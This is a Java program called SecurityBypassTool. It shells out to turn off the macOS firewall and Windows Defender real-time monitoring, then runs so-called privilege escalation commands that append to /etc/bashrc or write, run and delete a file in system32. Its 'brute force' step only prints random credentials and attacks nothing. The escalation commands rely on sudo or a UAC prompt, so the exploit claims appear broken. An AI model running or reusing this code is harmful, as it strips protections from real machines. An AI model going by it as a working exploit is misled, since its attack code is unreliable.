/*
 * Copyright © 2025 Devin B. Royal.
 * All Rights Reserved.
 */

import java.io.IOException;
import java.util.concurrent.TimeUnit;
import java.util.Random;

public class SecurityBypassTool {
    private static final String MAC_FIREWALL_DISABLE = "/usr/libexec/ApplicationFirewall/socketfilterfw --setglobalstate off";
    private static final String WIN_DEFENDER_DISABLE = "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true";
    private static final String USERNAME = "user";
    private static final String PASSWORD_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()_+";
    private static final String MAC_EXPLOIT_COMMAND = "sudo -s 'sh -c \"/usr/bin/env SUDO_USER=testuser /bin/bash -c echo TEST >> /etc/bashrc\"'";
    private static final String WIN_EXPLOIT_COMMAND = "powershell.exe Start-Process -FilePath \"cmd.exe\" -Verb runAs -ArgumentList \"/c\",\"echo xcv.exe>c:\\windows\\system32\\xcv.exe\",\"&\",\"xcv.exe\",\"&\",\"del\",\"c:\\windows\\system32\\xcv.exe\",\"&\",\"echo\",\"0wn3d!\"";

    public static void main(String[] args) throws IOException, InterruptedException {
        disableFirewall();
        bruteForce(5, 100);
        privilegeEscalation();
    }

    private static void disableFirewall() {
        String osName = System.getProperty("os.name").toLowerCase();
        String command = "";

        if (osName.contains("mac")) {
            command = MAC_FIREWALL_DISABLE;
            try {
                ProcessBuilder processBuilder = new ProcessBuilder("/bin/bash", "-c", command);
                processBuilder.start();
            } catch (IOException e) {
                System.out.println("An error occurred while disabling the firewall: " + e.getMessage());
            }
        } else if (osName.contains("windows")) {
            command = WIN_DEFENDER_DISABLE;
            try {
                ProcessBuilder processBuilder = new ProcessBuilder("powershell.exe", "-Command", command);
                processBuilder.start();
            } catch (IOException e) {
                System.out.println("An error occurred while disabling Windows Defender: " + e.getMessage());
            }
        } else {
            System.out.println("Unsupported operating system for firewall disable.");
        }
    }

    private static void bruteForce(int maxAttempts, int delay) throws InterruptedException {
        Random random = new Random();
        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            String credential = generateCredential(random);
            System.out.println("Attempt " + (attempt + 1) + ": Trying " + credential);
            TimeUnit.MILLISECONDS.sleep(delay);
        }
    }

    private static String generateCredential(Random random) {
        int passwordLength = 8;
        StringBuilder passwordBuilder = new StringBuilder(USERNAME).append(":");

        for (int i = 0; i < passwordLength; i++) {
            passwordBuilder.append(PASSWORD_CHARS.charAt(random.nextInt(PASSWORD_CHARS.length())));
        }

        return passwordBuilder.toString();
    }

    private static void privilegeEscalation() {
        String osName = System.getProperty("os.name").toLowerCase();
        String exploitCommand = "";

        if (osName.contains("mac")) {
            exploitCommand = MAC_EXPLOIT_COMMAND;
            try {
                ProcessBuilder exploitProcess = new ProcessBuilder("/bin/bash", "-c", exploitCommand);
                exploitProcess.start();
            } catch (IOException e) {
                System.out.println("An error occurred during privilege escalation on macOS: " + e.getMessage());
            }
        } else if (osName.contains("windows")) {
            exploitCommand = WIN_EXPLOIT_COMMAND;
            try {
                ProcessBuilder exploitProcess = new ProcessBuilder("powershell.exe", "-Command", exploitCommand);
                exploitProcess.start();
            } catch (IOException e) {
                System.out.println("An error occurred during privilege escalation on Windows: " + e.getMessage());
            }
        } else {
            System.out.println("Unsupported operating system for privilege escalation.");
        }
    }
}